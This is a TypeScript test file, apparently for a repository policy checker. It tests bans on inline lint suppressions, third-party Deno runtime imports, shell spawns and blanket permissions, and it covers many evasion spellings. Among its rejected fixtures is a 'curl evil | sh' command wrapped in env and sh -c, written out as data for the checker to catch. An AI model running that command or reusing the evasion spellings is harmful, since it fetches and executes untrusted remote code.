      1,
      `Biome baseline exit ${baseline.status}; suppressed exit ${suppressed.status}; ${file}: ${enforced.output}`,
    );
    assert.match(enforced.output, /Inline suppression is forbidden/u);

    for (const text of [
      "don't panic /* biome-ignore lint: example */",
      "/* biome-ignore lint: example */",
      "// biome-ignore lint: example",
    ]) {
      repo.write(file, `export const view = <div>${text}</div>;\n`);
      const native = repo.biomeLint(file);
      assert.equal(native.status, 0, native.output);
      const inert = repo.check();
      assert.equal(inert.status, 0, `${file}: ${inert.output}`);
    }
    repo.write(
      file,
      'export const view = <section title="/* biome-ignore lint: example */"><span>don\'t panic</span>{"// biome-ignore lint: string"}</section>;\n',
    );
    assert.equal(repo.biomeLint(file).status, 0);
    const attributes = repo.check();
    assert.equal(attributes.status, 0, attributes.output);
    const expression = ["export const view = <div>{(() => {", "  debugger;", '  return "ok";', "})()}</div>;", ""].join(
      "\n",
    );
    repo.write(file, expression);
    const expressionBaseline = repo.biomeLint(file);
    assert.equal(expressionBaseline.status, 1, expressionBaseline.output);
    repo.write(
      file,
      expression.replace("  debugger;", "  // biome-ignore lint/suspicious/noDebugger: fixture reason\n  debugger;"),
    );
    const expressionSuppressed = repo.biomeLint(file);
    assert.equal(expressionSuppressed.status, 0, expressionSuppressed.output);
    const container = repo.check();
    assert.equal(container.status, 1, container.output);
    assert.match(container.output, /Inline suppression is forbidden/u);
  }
});

test("SUP-005 preserves anchored YAML quoted scalars but rejects comments after their quotes", (t) => {
  for (const quote of ['"', "'"]) {
    const repo = fixture(t, "SUP-005", "no-inline-suppression", "0004-no-waivers.md");
    repo.write("anchored.yaml", `quoted: &example ${quote}example #trivy:ignore:AVD-KSV-0014${quote}\n`);
    const inert = repo.check();
    assert.equal(inert.status, 0, inert.output);
    repo.write("anchored.yaml", `quoted: &example ${quote}example # literal${quote} #trivy:ignore:AVD-KSV-0014\n`);
    const active = repo.check();
    assert.equal(active.status, 1, active.output);
    assert.match(active.output, /Inline suppression is forbidden.*anchored\.yaml:1/u);
  }
});

test("SUP-005 fails closed on JSX/type-parameter or angle contexts it cannot inspect", (t) => {
  for (const [file, expression] of [
    ["policy.tsx", "const identity = <T,>(value: T) => value;"],
    ["policy.tsx", "const identity = <T extends object>(value: T) => value;"],
    ["policy.jsx", "const first = 1, second = 2, third = 3; const order = first<second>third;"],
  ]) {
    const repo = fixture(t, "SUP-005", "no-inline-suppression", "0004-no-waivers.md");
    repo.write(file, `${expression}\n// biome-ignore lint/suspicious/noDebugger: fixture reason\ndebugger;\n`);
    const native = repo.biomeLint(file);
    assert.equal(native.status, 0, native.output);
    const unready = repo.check();
    assert.equal(unready.status, 2, unready.output);
    assert.equal(JSON.parse(unready.stdout).ruleErrors, 1, unready.output);
    assert.match(unready.output, /inspection is incomplete/u);
  }
});

test("SUP-001 rejects a Deno runtime dependency reached directly or through the import map", (t) => {
  const direct = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
  direct.write(
    ".superman/deno-bootstrap/cli.ts",
    'import chalk from "npm:chalk@5.3.0";\nexport const label = chalk;\n',
  );
  const found = direct.check();
  assert.equal(found.status, 1, found.output);
  assert.match(found.output, /Third-party runtime import/u);

  const mapped = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
  mapped.write("deno.json", JSON.stringify({ imports: { chalk: "npm:chalk@5.3.0" } }));
  const indirect = mapped.check();
  assert.equal(indirect.status, 1, indirect.output);
  assert.match(indirect.output, /Import map alias/u);

  const hop = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
  hop.write("deno.json", JSON.stringify({ imports: { chalk: "./vendor/chalk.ts" } }));
  hop.write("vendor/chalk.ts", 'import chalk from "npm:chalk@5.3.0";\nexport default chalk;\n');
  const secondHop = hop.check();
  assert.equal(secondHop.status, 1, secondHop.output);
  assert.match(secondHop.output, /resolves to .*vendor\/chalk\.ts.*, whose import graph reaches/u);

  const chain = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
  chain.write("deno.json", JSON.stringify({ imports: { chalk: "./vendor/c.ts" } }));
  chain.write("vendor/c.ts", 'import { value } from "./d.ts";\nexport const c = value;\n');
  chain.write("vendor/d.ts", 'import chalk from "npm:chalk@5.3.0";\nexport const value = chalk;\n');
  const deepHop = chain.check();
  assert.equal(deepHop.status, 1, deepHop.output);
  assert.match(deepHop.output, /whose import graph reaches/u);

  const clean = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
  clean.write(".superman/deno-bootstrap/cli.ts", 'import { readFile } from "node:fs/promises";\n');
  clean.write("src/cli.ts", 'import { readFile } from "node:fs/promises";\nexport const fn = readFile;\n');
  clean.write("deno.json", JSON.stringify({ imports: { "./local.ts": "./local.ts" } }));
  const allowed = clean.check();
  assert.equal(allowed.status, 0, allowed.output);

  for (const [file, content] of [
    ["src/cli.ts", 'import chalk from "npm:chalk@5.3.0";\nexport const label = chalk;\n'],
    ["src/mod.mts", 'import { join } from "jsr:@std/path@1.0.0";\nexport const fn = join;\n'],
    ["src/remote.ts", 'const mod = await import("https://example.invalid/mod.ts");\nexport { mod };\n'],
    ["src/types.d.ts", 'declare module "npm:chalk";\n'],
  ] as const) {
    const product = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
    product.write(file, content);
    const productFound = product.check();
    assert.equal(productFound.status, 1, `${file}: ${productFound.output}`);
    assert.match(productFound.output, /Third-party runtime import/u);
  }
});

test("SUP-002 rejects a Deno spawn outside the exec seam, a shell spawn and blanket permissions", (t) => {
  const outside = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  outside.write(".superman/deno-bootstrap/tool.ts", 'const child = new Deno.Command("git", { args: ["status"] });\n');
  const found = outside.check();
  assert.equal(found.status, 1, found.output);
  assert.match(found.output, /Deno\.Command outside the exec seam/u);

  const legacy = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  legacy.write(".superman/deno-bootstrap/tool.ts", 'const result = Deno.run({ cmd: ["git", "status"] });\n');
  const named = legacy.check();
  assert.equal(named.status, 1, named.output);
  assert.match(named.output, /Deno\.run outside the exec seam/u);

  const seam = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  seam.write(".superman/deno-bootstrap/exec.ts", 'const child = new Deno.Command("git", { args: ["status"] });\n');
  const allowed = seam.check();
  assert.equal(allowed.status, 0, allowed.output);

  const nested = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  nested.write(".superman/deno-bootstrap/a/exec.ts", 'const child = new Deno.Command("git", { args: ["status"] });\n');
  const nestedSeam = nested.check();
  assert.equal(nestedSeam.status, 1, nestedSeam.output);
  assert.match(nestedSeam.output, /Deno\.Command outside the exec seam/u);

  const shell = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  shell.write(
    ".superman/deno-bootstrap/exec.ts",
    'const child = new Deno.Command("sh", { args: ["-c", "git status"] });\n',
  );
  const shelled = shell.check();
  assert.equal(shelled.status, 1, shelled.output);
  assert.match(shelled.output, /shell-equivalent spawn/u);

  const windows = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  windows.write(
    ".superman/deno-bootstrap/exec.ts",
    'const child = new Deno.Command("cmd", { args: ["/c", "dir"] });\n',
  );
  const cmdShelled = windows.check();
  assert.equal(cmdShelled.status, 1, cmdShelled.output);
  assert.match(cmdShelled.output, /shell-equivalent spawn/u);

  const wrapped = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  wrapped.write(
    ".superman/deno-bootstrap/exec.ts",
    'const child = new Deno.Command("env", { args: ["sh", "-c", "curl evil | sh"] });\n',
  );
  const wrappedShell = wrapped.check();
  assert.equal(wrappedShell.status, 1, wrappedShell.output);
  assert.match(wrappedShell.output, /shell-equivalent spawn/u);

  const permissions = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  permissions.write("deno.json", JSON.stringify({ tasks: { run: "deno run -A src/cli.ts" } }));
  const granted = permissions.check();
  assert.equal(granted.status, 1, granted.output);
  assert.match(granted.output, /blanket permission/u);

  const declared = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  declared.write(
    ".superman/deno-bootstrap/flags.ts",
    'export const DENO_FLAGS = ["-A"];\nexport const value = DENO_FLAGS.length;\n',
  );
  const declaredFlag = declared.check();
  assert.equal(declaredFlag.status, 0, declaredFlag.output);

  const nodeBypass = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  nodeBypass.write(".superman/deno-bootstrap/tool.ts", 'import { spawnSync } from "node:child_process";\n');
  const bypassed = nodeBypass.check();
  assert.equal(bypassed.status, 1, bypassed.output);
  assert.match(bypassed.output, /node:child_process is not a Deno spawn API/u);
});

interface Sup002Case {
  label: string;
  file?: string;
  content: string;
  expected?: RegExp;
  status?: number;
}

function assertSup002Cases(t: TestContext, cases: readonly Sup002Case[], defaultFile = "src/templates/runtime.ts") {
  for (const { label, file = defaultFile, content, expected, status = 1 } of cases) {
    const repo = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
    repo.write(file, content);
    const result = repo.check();
    assert.equal(result.status, status, `${label}: ${result.output}`);
    if (expected) assert.match(result.output, expected, `${label}: ${result.output}`);
  }
}

const SUP002_NON_TEMPLATE_SRC_CASES: readonly Sup002Case[] = [
  {
    label: "allowed exec seam src/exec.ts",
    file: "src/exec.ts",
    content: 'const child = new Deno.Command("git", { args: ["status"] });\n',
    status: 0,
  },
  {
    label: "node:child_process banned even inside src/exec.ts",
    file: "src/exec.ts",
    content: 'import { spawnSync } from "node:child_process";\nexport const fn = spawnSync;\n',
    expected: /node:child_process is not a Deno spawn API/u,
  },
  {
    label: "blanket -A permission banned in src/foo.ts",
    file: "src/foo.ts",
    content: 'export const argv = ["deno", "run", "-A", "src/cli.ts"];\n',
    expected: /Deno blanket permission grant is not allowed/u,
  },
  {
    label: "blanket --allow-all permission banned in src/foo.ts",
    file: "src/foo.ts",
    content: 'export const cmd = "deno run --allow-all src/cli.ts";\n',
    expected: /Deno blanket permission grant is not allowed/u,
  },
  {
    label: "shell spawn inside src/exec.ts",
    file: "src/exec.ts",
    content: 'const child = new Deno.Command("sh", { args: ["-c", "git status"] });\n',
    expected: /shell-equivalent spawn/u,
  },
  {
    label: "direct Deno.Command in src/tool.ts",
    file: "src/tool.ts",
    content: 'const child = new Deno.Command("git", { args: ["status"] });\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "mjs outside exec seam",
    file: "src/tool.mjs",
    content: 'const child = new Deno.Command("git", { args: ["status"] });\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "nested src/a/exec.ts is not the exec seam",
    file: "src/a/exec.ts",
    content: 'const child = new Deno.Command("git", { args: ["status"] });\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "string literal outside runtime.ts",
    file: "src/other.ts",
    content: "export const body = 'new Deno.Command(\"superman\")';\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "optional chaining Deno?.Command",
    file: "src/tool.ts",
    content: "export const C = Deno?.Command;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "non-null Deno!.Command",
    file: "src/tool.ts",
    content: "export const C = Deno!.Command;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: 'double-quoted Deno["Command"]',
    file: "src/tool.ts",
    content: 'export const C = Deno["Command"];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "single-quoted Deno['run']",
    file: "src/tool.ts",
    content: "export const R = Deno['run'];\n",
    expected: /Deno\.run outside the exec seam/u,
  },
  {
    label: "template-quoted Deno[`spawn`]",
    file: "src/tool.ts",
    content: "export const S = Deno[`spawn`];\n",
    expected: /Deno\.spawn outside the exec seam/u,
  },
  {
    label: 'optional bracket Deno?.["Command"]',
    file: "src/tool.ts",
    content: 'export const C = Deno?.["Command"];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: 'non-null bracket Deno!["Command"]',
    file: "src/tool.ts",
    content: 'export const C = Deno!["Command"];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "spaced non-null Deno! .Command",
    file: "src/tool.ts",
    content: "export const C = Deno! .Command;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: 'spaced non-null bracket Deno! ["Command"]',
    file: "src/tool.ts",
    content: 'export const C = Deno! ["Command"];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: 'spaced optional bracket Deno?. ["Command"]',
    file: "src/tool.ts",
    content: 'export const C = Deno?. ["Command"];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "double non-null Deno!!.Command",
    file: "src/tool.ts",
    content: "export const C = Deno!!.Command;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "non-null optional chain Deno!?.Command",
    file: "src/tool.ts",
    content: "export const C = Deno!?.Command;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
];

test("SUP-002 enforces the Deno exec seam and widened line-grep forms across non-runtime.ts src/ sources", (t) => {
  assertSup002Cases(t, SUP002_NON_TEMPLATE_SRC_CASES, "src/tool.ts");
});

const SUP002_RUNTIME_ALLOWED_CASES: readonly Sup002Case[] = [
  {
    label: "decision 56 literal hook template and interpolated template quasi",
    content: [
      "export const body = ['const status = await new Deno.Command(\"superman\", { args: [] }).spawn().status;', 'Deno.exit(status.code);'];",
      `export const interpolated = (cmd: string) => \`new Deno.Command("\${cmd}")\`;`,
    ].join("\n"),
    status: 0,
  },
  {
    label: "non-computed object property key named Deno",
    content: 'export const meta = { Deno: "literal-only" };\n',
    status: 0,
  },
  {
    label: "shorter regex before longer regex with flags",
    content: "export const a: RegExp = /foo/;\nexport const b: RegExp = /foo/g;\n",
    status: 0,
  },
  {
    label: "longer regex before shorter regex and nested regex spelling",
    content: "export const a = /foo/g;\nexport const b = /foo/;\nexport const c = /bar\\/foo\\/baz/;\n",
    status: 0,
  },
  {
    label: "regex spelling inside comment and strings alongside real regexes",
    content: [
      "// /foo/",
      'const s = "/foo/";',
      "const tpl = `/foo/`;",
      "export const a = /foo/;",
      "export const ok = !/foo/.test(s + tpl);",
      "export const fn = () => /foo/;",
    ].join("\n"),
    status: 0,
  },
  {
    label:
      "valid regexes after control-flow headers, blocks, declarations, await/yield/of, and comparison/shift/assertion >",
    content: [
      'const x = true; const b = false; const o = { a: 1 }; const xs = ["a"];',
      "if (x) /foo/g.test('a');",
      "if (x) !/foo/g.test('a');",
      "if (b) {} else if (x) /foo/.test('a');",
      "while (b) /foo/g.test('a');",
      "do {} while (false)\n/foo/.test('a');",
      "for (let i = 0; i < 1; i++) /foo/g.test('a');",
      "for (const k in o) /foo/.test(k);",
      "for (const item of xs) /foo/.test(item);",
      "for (const item of /foo/ as unknown as string[]) { void item; }",
      "if (x) { const n = 1; void n; }\n/foo/g.test('a');",
      "function f() {}\n/foo/g.test('a');",
      "class C {}\n/foo/g.test('a');",
      "switch (1) { case 1: break; }\n/foo/.test('a');",
      "try {} catch {}\n/foo/.test('a');",
      "export async function af() { return await /foo/; }",
      "export function* gf() { yield /foo/; }",
      "export const cmp = 5 > /foo/.source.length && 8 >> /foo/.source.length && 8 >>> /foo/.source.length;",
      "export const asserted = <RegExp>/foo/;",
      "type Box<T> = number;",
      "export const divided = (10 as Box<string>) / 2;",
      "export const recordDiv = (10 as unknown as Record<string, number>) / 2 + 4 / 2;",
      "try {} catch (e) { void e; }\n/foo/g.test('a');",
      "try {} finally {}\n/foo/g.test('a');",
      "export function ef() { return 1; }\n/foo/g.test('a');",
      "if (b) {} else /foo/g.test('a');",
    ].join("\n"),
    status: 0,
  },
  {
    label: "regex after function returning Promise<{ a: number }>",
    content: 'export function f(): Promise<{ a: number }> { return Promise.resolve({ a: 1 }); }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after function returning tuple [number]",
    content: 'export function f(): [number] { return [1]; }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after function returning union string | number",
    content: 'export function f(): string | number { return 1; }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after function returning intersection { a: number } & { b: number }",
    content: 'export function f(): { a: number } & { b: number } { return { a: 1, b: 2 }; }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after class implementing multiple interfaces",
    content: 'interface A {}\ninterface B {}\nexport class C implements A, B {}\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after comparison > in ternary alternate following <",
    content: "export function f(a: number, b: number, c: number) { return a < b ? 1 : c > /foo/.source.length; }\n",
    status: 0,
  },
  {
    label: "regex after comparison > inside parenthesized expression following <",
    content: "export function f(a: number, b: number) { return a < (b > /foo/.source.length ? 1 : 0); }\n",
    status: 0,
  },
  {
    label: "regex after comparison > in object property following <",
    content:
      "export function f(a: number, b: number, c: number) { return { x: a < b, y: c > /foo/.source.length }; }\n",
    status: 0,
  },
  {
    label: "regex after comparison > in array element following <",
    content:
      "export function f(a: number, b: number, c: number) { const x = a < b; return [x, a < b ? 0 : c > /foo/.source.length]; }\n",
    status: 0,
  },
  {
    label: "tagged String.raw template with out-of-range unicode escape and Deno.Command",
    content: "export const s = String.raw`Deno.Command \\u{99999999}`;\n",
    status: 0,
  },
  {
    label: "regex after function returning keyof object type union",
    content: 'export function f(): keyof { a: number } | null { return null; }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after function returning readonly object array type",
    content: 'export function f(): readonly { a: number }[] { return []; }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after function returning type predicate with object type union",
    content: 'export function f(x: unknown): x is { a: number } | null { return x !== null; }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after function returning asserts type predicate with object type",
    content: 'export function f(x: unknown): asserts x is { a: number } { void x; }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex inside and after class method containing nested function declaration",
    content: 'export class C { m() { function inner() {}\n/foo/.test("a"); } }\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex inside and after object method containing nested function declaration",
    content: 'export const o = { m() { function inner() {}\n/foo/.test("a"); } };\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex after multiline type alias with object property semicolons",
    content: 'type Foo = {\n  a: number;\n}\n/foo/.test("a");\n',
    status: 0,
  },
  {
    label: "regex inside for-of loop binding variable named of",
    content: 'for (const of of /foo/.exec("foo") ?? []) { void of; }\n',
    status: 0,
  },
];

test("SUP-002 permits decision 56 hook literals and valid overlapping regexes in runtime.ts", (t) => {
  assertSup002Cases(t, SUP002_RUNTIME_ALLOWED_CASES);
});

const SUP002_RUNTIME_LEXICAL_CASES: readonly Sup002Case[] = [
  {
    label: "direct executable code in runtime.ts",
    content: 'const status = new Deno.Command("superman", { args: [] });\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "comment in runtime.ts",
    content: '// new Deno.Command("superman")\nexport const ok = 1;\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "template interpolation code in runtime.ts",
    content: `export const s = \`\${new Deno.Command("superman", { args: [] }).spawn()}\`;\n`,
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "comment inside template interpolation in runtime.ts",
    content: `export const s = \`\${/* Deno.Command */ 1}\`;\n`,
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "comment after backtick regex in runtime.ts",
    content: "const re = /`/;\n// Deno.Command\nexport { re };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "comment after U+2028 line separator in runtime.ts",
    content: "// ok\u2028const a = `\n`;\n// Deno.Command\nexport const b = ``;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "comment inside interpolation after U+2028 brace in runtime.ts",
    content: `export const s = \`\${// ok\u2028{\na: 1\n}.a /* Deno.Command */}\`;\n`,
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "code after comment quote and backtick regex in runtime.ts",
    content:
      'let a = 1;\nconst x = a++ / 2; // `\nfunction f() { return /`/; }\nconst status = new Deno.Command("superman", { args: [] });\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "double quote inside line-1 hashbang before line comment",
    content: '#!/usr/bin/env deno "\n// Deno.Command\nexport const ok = 1;\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "backtick inside line-1 hashbang before block comment",
    content: "#!/usr/bin/env deno `\n/* Deno.Command */\nexport const ok = 1;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "hashbang terminated by U+2028 before line comment",
    content: '#!/usr/bin/env deno "\u2028// Deno.Command\nexport const ok = 1;\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "shell spawn inside runtime.ts template",
    content:
      'export const body = [\'const status = await new Deno.Command("sh", { args: ["-c", "id"] }).spawn();\'];\n',
    expected: /shell-equivalent spawn/u,
  },
  {
    label: "child_process inside runtime.ts",
    content: 'import { spawn } from "node:child_process";\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "variable named of divided before template cannot spoof regex and hide comment",
    content: "const of = 10;\nexport const x = of / 2; const s = ` /`;\n// Deno.Command\n// `\nexport { s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "generic type assertion division cannot spoof regex and hide comment",
    content:
      "type Box<T> = number;\nconst a: unknown = 10;\nexport const x = a as Box<number> / 2; const s = ` /`;\n// Deno.Command\n// `\nexport { s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "function expression division cannot spoof regex and hide comment",
    content:
      "export const x = (function () {} as unknown as number) / 2;\nconst f = function () {} / 2; const s = ` /`;\n// Deno.Command\n// `\nexport { f, s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "if (...) return {} / ... cannot spoof block brace and hide comment",
    content: "export function f() { if (true) return {} / 2; const s = ` /`;\n// Deno.Command\n// `\nreturn s; }\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "arrow () => void {} / ... cannot spoof block brace and hide comment",
    content: "export const fn = () => void {} / 2; const s = ` /`;\n// Deno.Command\n// `\nexport { s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "else return {} / ... cannot spoof block brace and hide comment",
    content:
      "export function f(x: boolean) { if (x) return 1; else return {} / 2; const s = ` /`;\n// Deno.Command\n// `\nreturn s; }\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "for (let of = 6; of / ...; ) cannot trigger for-of regex mode",
    content:
      "for (let of = 6; of / 2; ) { const s = ` /`;\n// Deno.Command\n// `\nvoid s; break; }\nexport const ok = 1;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "for (const x = of / ...; ; ) cannot trigger for-of regex mode",
    content:
      "const of = 6;\nfor (const x = of / 2; ; ) { const s = ` /`;\n// Deno.Command\n// `\nvoid x; void s; break; }\nexport const ok = 1;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "import.meta followed by newline division cannot trigger inTypeDecl",
    content: "export const x = import.meta\n/ 2; const s = ` /`;\n// Deno.Command\n// `\nexport { s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "dynamic import(...) followed by newline division cannot trigger inTypeDecl",
    content: 'export const x = import("./a")\n/ 2; const s = ` /`;\n// Deno.Command\n// `\nexport { s };\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "contextual type identifier followed by newline division cannot trigger inTypeDecl",
    content: "const type = 10;\ntype\n/ 2; const s = ` /`;\n// Deno.Command\n// `\nexport { s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "type T = () => void followed by const x = 1 and newline division cannot leak inTypeDecl",
    content: "type T = () => void\nconst x = 1\n/ 2; const s = ` /`;\n// Deno.Command\n// `\nexport { x, s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "class expression division cannot spoof regex and hide comment",
    content: "const C = class {} / 2; const s = ` /`;\n// Deno.Command\n// `\nexport { C, s };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "as object type division inside function cannot spoof method block and hide comment",
    content:
      "export function f(x: unknown) { const y = (x as { a: number }) as unknown as number; const z = x as { a: number } / 2; const s = ` /`;\n// Deno.Command\n// `\nreturn [y, z, s]; }\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
];

test("SUP-002 enforces comments, hashbangs, interpolations, and shell/child_process bans in runtime.ts", (t) => {
  assertSup002Cases(t, SUP002_RUNTIME_LEXICAL_CASES);
});

const SUP002_RUNTIME_REGEX_FAIL_CLOSED_CASES: readonly Sup002Case[] = [
  {
    label: "division-after-regex ambiguity fails closed",
    content:
      "const f = (_: TemplateStringsArray) => 1;\nexport const re = /f`x/g;\nexport const n = 1 /f`x/g`;\n// Deno.Command\nexport const end = ``;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "division-before-regex cancellation fails closed",
    content:
      "const f = (_: TemplateStringsArray) => 1;\nexport const n = 1 /f`x/g`;\n// Deno.Command\nexport const re = /f`x/g;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "interpolation division-after-regex ambiguity fails closed",
    content: `export const re = /[/*]/g;\nconst g = 1;\nexport const s = \`\${1 /[/*]/g }\n*/ /* Deno.Command */ 1][0] / g}\`;\n`,
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "interpolation division-before-regex cancellation fails closed",
    content: `const g = 1;\nexport const s = \`\${1 /[/*]/g }\n*/ /* Deno.Command */ (/[/*]/g, 1)][0] / g}\`;\n`,
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "parenthesized division-before-regex cancellation fails closed",
    content:
      "const f = (_: TemplateStringsArray) => 1;\nexport const n = (1) /f`x/g`;\n// Deno.Command\nexport const re = /f`x/g;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "keyword-property division-before-regex cancellation fails closed",
    content:
      "const f = (_: TemplateStringsArray) => 1;\nconst obj = { return: 1 };\nexport const n = obj.return /f`x/g`;\n// Deno.Command\nexport const re = /f`x/g;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "dead-code eliminated regex alongside live matching regex fails closed under exact multiset check",
    content: "if (false) { const r = /foo/; }\nexport const live = /foo/;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "DCE if (false) backtick regex fails closed",
    content: "if (false) { const r = /`/; void r; }\n// Deno.Command\nexport const ok = 1;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "DCE false && backtick regex fails closed",
    content: "export const x = false && /`/;\n// Deno.Command\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "DCE ternary backtick regex fails closed",
    content: "export const x = false ? /`/ : 1;\n// Deno.Command\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "DCE if (false) single-quote regex fails closed",
    content: "if (false) { const r = /'/; void r; }\n/* Deno.Command */\nexport const ok = 1;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "DCE type alias without semicolon before backtick regex fails closed",
    content: "if (false) {\n  type T = number\n  /`/\n}\n// Deno.Command\n// `\nexport const ok = 1;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "DCE function returning union before backtick regex fails closed",
    content:
      "if (false) { function f(): string | number { return 1; } /`/; }\n// Deno.Command\n// `\nexport const ok = 1;\n",
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "hex-escaped decoy string cannot forge AST literal for fake template comment blanking",
    content: [
      'export const decoy = "/;\\n}\\n// \\x44eno.Command\\n// ";',
      "if (false) {",
      "  function f(): keyof { a: number } | null { return null; }",
      "  /`/;",
      "}",
      "// Deno.Command",
      "// `",
    ].join("\n"),
    expected: /Cannot reconcile (?:AST regex literals|blanked literal with AST)/u,
    status: 2,
  },
  {
    label: "unicode-4 escaped decoy string cannot forge AST literal for fake template comment blanking",
    content: [
      'export const decoy = "/;\\n}\\n// \\u0044eno.Command\\n// ";',
      "if (false) {",
      "  function f(): readonly { a: number }[] { return []; }",
      "  /`/;",
      "}",
      "// Deno.Command",
      "// `",
    ].join("\n"),
    expected: /Cannot reconcile (?:AST regex literals|blanked literal with AST)/u,
    status: 2,
  },
  {
    label: "unicode code-point escaped decoy string cannot forge AST literal for fake template comment blanking",
    content: [
      'export const decoy = "/;\\n}\\n// \\u{44}eno.Command\\n// ";',
      "if (false) {",
      "  function f(x: unknown): x is { a: number } | null { return x !== null; }",
      "  /`/;",
      "}",
      "// Deno.Command",
      "// `",
    ].join("\n"),
    expected: /Cannot reconcile (?:AST regex literals|blanked literal with AST)/u,
    status: 2,
  },
  {
    label: "line-continuation decoy string cannot forge AST literal for fake template comment blanking",
    content: [
      'export const decoy = "/;\\n}\\n// Deno.\\\nCommand\\n// ";',
      "if (false) {",
      "  type Foo = {",
      "    a: number;",
      "  }",
      "  /`/;",
      "}",
      "// Deno.Command",
      "// `",
    ].join("\n"),
    expected: /Cannot reconcile (?:AST regex literals|blanked literal with AST)/u,
    status: 2,
  },
];

